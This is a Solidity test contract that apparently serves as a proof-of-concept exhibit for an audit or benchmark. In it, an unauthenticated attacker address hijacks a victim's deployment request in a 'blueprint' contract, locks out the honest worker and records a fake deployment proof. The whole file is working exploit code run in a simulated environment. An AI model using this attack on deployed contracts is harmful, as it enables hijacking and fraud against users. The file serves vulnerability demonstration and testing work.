// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9001_L06b1_r2 is ExhibitHarness {
    address victim = makeAddr("victim");
    address honestWorker = makeAddr("honestWorker");
    address attackerEOA = makeAddr("attackerEOA");

    function _mkRequest(address who, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(who);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attackerEOA);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pid1 = keccak256("project1");
        bytes32 pid2 = keccak256("project2");
        bytes32 req1 = _mkRequest(victim, pid1);
        bytes32 req2 = _mkRequest(victim, pid2);

        // probe before: honest worker picks up request1 - must succeed
        bytes memory data1 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid1, req1
        );
        vm.prank(honestWorker);
        (bool okBefore, ) = _probe("honestPickup", address(blueprint), data1);
        assertTrue(okBefore, "probe before failed");

        // attack: unauthenticated attacker hijacks request2
        vm.prank(attackerEOA);
        blueprint.submitDeploymentRequest(pid2, req2);

        // verify hijack
        (, address recordedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(recordedWorker, attackerEOA, "attacker not recorded as worker");

        // interleaved victim transaction
        vm.prank(victim);
        blueprint.createProjectID();

        // probe after: honest worker tries to pick up request2 - now blocked
        bytes memory data2 = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid2, req2
        );
        vm.prank(honestWorker);
        (bool okAfter, ) = _probe("honestPickup", address(blueprint), data2);
        assertFalse(okAfter, "honest worker not blocked");

        // attacker submits fraudulent proof
        vm.prank(attackerEOA);
        blueprint.submitProofOfDeployment(pid2, req2, "FAKE_PROOF_BY_ATTACKER");
        assertEq(blueprint.getDeploymentProof(req2), "FAKE_PROOF_BY_ATTACKER", "proof not hijacked");
    }
}
